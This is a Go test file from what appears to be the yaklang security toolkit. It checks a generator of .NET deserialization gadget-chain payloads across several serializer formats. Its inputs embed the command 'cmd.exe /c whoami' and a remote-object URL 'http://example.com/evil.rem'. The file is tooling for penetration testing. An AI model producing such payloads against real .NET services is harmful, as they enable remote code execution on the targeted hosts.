package dotnet

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"

	"github.com/yaklang/yaklang/common/gadget"
)

func testRequestFor(spec gadget.ChainSpec) *gadget.Request {
	switch spec.Name {
	case "DataSetXMLDiffGram":
		return &gadget.Request{Data: []byte("inner-diffgram-payload")}
	case "DLLReflection", "AxHostStateDLL":
		return &gadget.Request{Data: []byte("MZfake-dotnet-assembly-bytes")}
	case "ObjectRef", "VeeamCryptoKeyInfo":
		return &gadget.Request{URL: "http://example.com/evil.rem"}
	default:
		return &gadget.Request{Program: "cmd.exe", ProgramArg: "/c whoami"}
	}
}

func read7BitEncodedInt(data []byte) (value int, size int, ok bool) {
	for i := 0; i < len(data) && i < 5; i++ {
		b := data[i]
		value |= int(b&0x7f) << (7 * i)
		if b&0x80 == 0 {
			return value, i + 1, true
		}
	}

	return 0, 0, false
}

func assertPayload(t *testing.T, spec gadget.ChainSpec, formatter string, payload []byte) {
	t.Helper()

	if len(payload) == 0 {
		t.Fatalf("%s/%s: empty payload", spec.Name, formatter)
	}

	switch formatter {
	case BinaryFormatter:
		if payload[0] != byte(RecordTypeEnumMap["SerializedStreamHeader"]) {
			t.Fatalf("%s/BinaryFormatter: expected serialization header byte 0x00, got 0x%02x", spec.Name, payload[0])
		}
		if payload[len(payload)-1] != byte(RecordTypeEnumMap["MessageEnd"]) {
			t.Fatalf("%s/BinaryFormatter: expected MessageEnd byte 0x0b, got 0x%02x", spec.Name, payload[len(payload)-1])
		}
	case LOSFormatter:
		if len(payload) < 4 || payload[0] != 0xff || payload[1] != 0x01 || payload[2] != byte(50) {
			t.Fatalf("%s/LOSFormatter: invalid LOS header % x", spec.Name, payload[:min(4, len(payload))])
		}
		declared, prefixLen, ok := read7BitEncodedInt(payload[3:])
		if !ok {
			t.Fatalf("%s/LOSFormatter: invalid 7-bit length prefix", spec.Name)
		}
		if got := len(payload) - 3 - prefixLen; got != declared {
			t.Fatalf("%s/LOSFormatter: declared length %d != actual %d", spec.Name, declared, got)
		}
	case SOAPFormatter:
		text := string(payload)
		if !strings.HasPrefix(text, "<SOAP-ENV:Envelope") {
			t.Fatalf("%s/SOAPFormatter: missing SOAP-ENV:Envelope prefix: %q", spec.Name, text[:min(64, len(text))])
		}
		if !strings.Contains(text, "<SOAP-ENV:Body>") || !strings.HasSuffix(text, "</SOAP-ENV:Envelope>") {
			t.Fatalf("%s/SOAPFormatter: malformed SOAP envelope", spec.Name)
		}
		if strings.Contains(text, "SOAP-ENV:Fault") {
			t.Fatalf("%s/SOAPFormatter: unexpected exception/fault payload", spec.Name)
		}
	case SOAPFormatterWithExceptions:
		text := string(payload)
		if !strings.HasPrefix(text, "<SOAP-ENV:Envelope") || !strings.HasSuffix(text, "</SOAP-ENV:Envelope>") {
			t.Fatalf("%s/SOAPFormatterWithExceptions: malformed SOAP envelope", spec.Name)
		}
		if !strings.Contains(text, "SOAP-ENV:Fault") {
			t.Fatalf("%s/SOAPFormatterWithExceptions: missing SOAP-ENV:Fault snippet", spec.Name)
		}
	case JSONFormatter:
		var decoded map[string]any
		if err := json.Unmarshal(payload, &decoded); err != nil {
			t.Fatalf("%s/JSONFormatter: invalid JSON: %v", spec.Name, err)
		}
		if _, ok := decoded["$type"]; !ok {
			t.Fatalf("%s/JSONFormatter: missing $type discriminator", spec.Name)
		}
	default:
		t.Fatalf("%s: unhandled formatter %q in test", spec.Name, formatter)
	}
}

func TestProviderList(t *testing.T) {
	p := NewProvider()

	if p.Lang() != "dotnet" {
		t.Fatalf("Lang() = %q", p.Lang())
	}
	if len(p.Aliases()) == 0 {
		t.Fatal("Aliases() is empty")
	}

	specs := p.List()
	if len(specs) != 12 {
		t.Fatalf("List() returned %d specs, want 12", len(specs))
	}

	seenNames := make(map[string]bool)
	seenAliases := make(map[string]bool)
	for _, spec := range specs {
		if spec.Name == "" || spec.Family == "" || spec.Desc == "" {
			t.Fatalf("incomplete spec: %+v", spec)
		}
		if len(spec.Params) == 0 {
			t.Fatalf("%s: no params declared", spec.Name)
		}
		if len(spec.Formatters) == 0 {
			t.Fatalf("%s: no formatters declared", spec.Name)
		}

		key := gadget.NormalizeName(spec.Name)
		if seenNames[key] {
			t.Fatalf("duplicate normalized name %q", spec.Name)
		}
		seenNames[key] = true

		for _, alias := range spec.Aliases {
			aliasKey := gadget.NormalizeName(alias)
			if seenNames[aliasKey] || seenAliases[aliasKey] {
				t.Fatalf("duplicate normalized alias %q on %s", alias, spec.Name)
			}
			seenAliases[aliasKey] = true
		}
	}

	// Forgiving lookup: case, slash, underscore, dash and dot are ignored.
	for input, want := range map[string]string{
		"TypeConfuseDelegate":    "TypeConfuseDelegate",
		"type/confuse_delegate":  "TypeConfuseDelegate",
		"type-confuse.delegate":  "TypeConfuseDelegate",
		"data_set_xml_diff_gram": "DataSetXMLDiffGram",
		"axhost-state-dll":       "AxHostStateDLL",
	} {
		got, ok := p.Get(input)
		if !ok {
			t.Fatalf("Get(%q) not found", input)
		}
		if got.Name != want {
			t.Fatalf("Get(%q) = %q, want %q", input, got.Name, want)
		}
	}

	if _, ok := p.Get("not-a-real-gadget"); ok {
		t.Fatal("Get() unexpectedly resolved an unknown name")
	}
}

func TestProviderGenerateMatrix(t *testing.T) {
	p := NewProvider()

	for _, spec := range p.List() {
		spec := spec
		for _, formatter := range spec.Formatters {
			formatter := formatter
			t.Run(spec.Name+"/"+formatter, func(t *testing.T) {
				req := testRequestFor(spec)
				req.Formatter = formatter

				payload, err := p.Generate(spec.Name, req)
				if err != nil {
					t.Fatalf("Generate(%s, %s) error: %v", spec.Name, formatter, err)
				}
				assertPayload(t, spec, formatter, payload)
			})
		}
	}
}

func TestProviderGenerateDefaultFormatter(t *testing.T) {
	p := NewProvider()

	for _, spec := range p.List() {
		spec := spec
		t.Run(spec.Name, func(t *testing.T) {
			payload, err := p.Generate(spec.Name, testRequestFor(spec))
			if err != nil {
				t.Fatalf("Generate(%s) error: %v", spec.Name, err)
			}
			assertPayload(t, spec, spec.Formatters[0], payload)
		})
	}
}

func TestProviderGenerateCaseInsensitiveFormatter(t *testing.T) {
	p := NewProvider()
	req := &gadget.Request{Program: "cmd.exe", ProgramArg: "/c whoami", Formatter: "soap_formatter"}
	payload, err := p.Generate("text-formatting-run-properties", req)
	if err != nil {
		t.Fatalf("Generate with normalized formatter: %v", err)
	}
	assertPayload(t, gadget.ChainSpec{Name: "TextFormattingRunProperties"}, SOAPFormatter, payload)
}

func TestProviderGeneratePositionalArgs(t *testing.T) {
	p := NewProvider()
	payload, err := p.Generate("TypeConfuseDelegate", &gadget.Request{Args: []string{"cmd.exe", "/c whoami"}, Formatter: BinaryFormatter})
	if err != nil {
		t.Fatalf("Generate positional args: %v", err)
	}
	if !bytes.Contains(payload, []byte("cmd.exe")) {
		t.Fatal("positional program was not embedded in payload")
	}
}

func TestProviderGenerateErrors(t *testing.T) {
	p := NewProvider()

	tests := []struct {
		name      string
		gadget    string
		req       *gadget.Request
		wantError string
	}{
		{name: "nil request", gadget: "TypeConfuseDelegate", req: nil, wantError: "nil request"},
		{name: "unknown gadget", gadget: "NoSuchGadget", req: &gadget.Request{}, wantError: "unknown gadget"},
		{name: "missing program", gadget: "TypeConfuseDelegate", req: &gadget.Request{}, wantError: "requires parameter \"Program\""},
		{name: "missing url", gadget: "ObjectRef", req: &gadget.Request{}, wantError: "requires parameter \"URL\""},
		{name: "missing data", gadget: "DLLReflection", req: &gadget.Request{}, wantError: "requires parameter \"Data\""},
		{name: "unsupported formatter", gadget: "TypeConfuseDelegate", req: &gadget.Request{Program: "cmd.exe", Formatter: SOAPFormatter}, wantError: "does not support formatter"},
		{name: "json gadget rejects binary", gadget: "ObjectDataProvider", req: &gadget.Request{Program: "cmd.exe", Formatter: BinaryFormatter}, wantError: "does not support formatter"},
		{name: "dll gadget rejects soap", gadget: "DLLReflection", req: &gadget.Request{Data: []byte("x"), Formatter: SOAPFormatter}, wantError: "does not support formatter"},
	}

	for _, tt := range tests {
		tt := tt
		t.Run(tt.name, func(t *testing.T) {
			_, err := p.Generate(tt.gadget, tt.req)
			if err == nil {
				t.Fatal("expected an error")
			}
			if !strings.Contains(err.Error(), tt.wantError) {
				t.Fatalf("error %q does not contain %q", err.Error(), tt.wantError)
			}
		})
	}
}

func min(a, b int) int {
	if a < b {
		return a
	}

	return b
}

func TestProviderListGetDeepCopy(t *testing.T) {
	p := NewProvider()

	specs := p.List()
	if len(specs) == 0 || len(specs[0].Params) == 0 {
		t.Fatal("provider returned no specs/params")
	}
	specs[0].Params[0].Name = "MUTATED"
	specs[0].Formatters[0] = "MUTATED"
	specs[0].Aliases = append(specs[0].Aliases, "MUTATED")

	got, ok := p.Get(specs[0].Name)
	if !ok {
		t.Fatalf("Get(%q) failed", specs[0].Name)
	}
	if got.Params[0].Name == "MUTATED" || got.Formatters[0] == "MUTATED" {
		t.Fatal("List returned slices share provider state")
	}

	got.Params[0].Name = "MUTATED"
	again, _ := p.Get(got.Name)
	if again.Params[0].Name == "MUTATED" {
		t.Fatal("Get returned slices share provider state")
	}
}
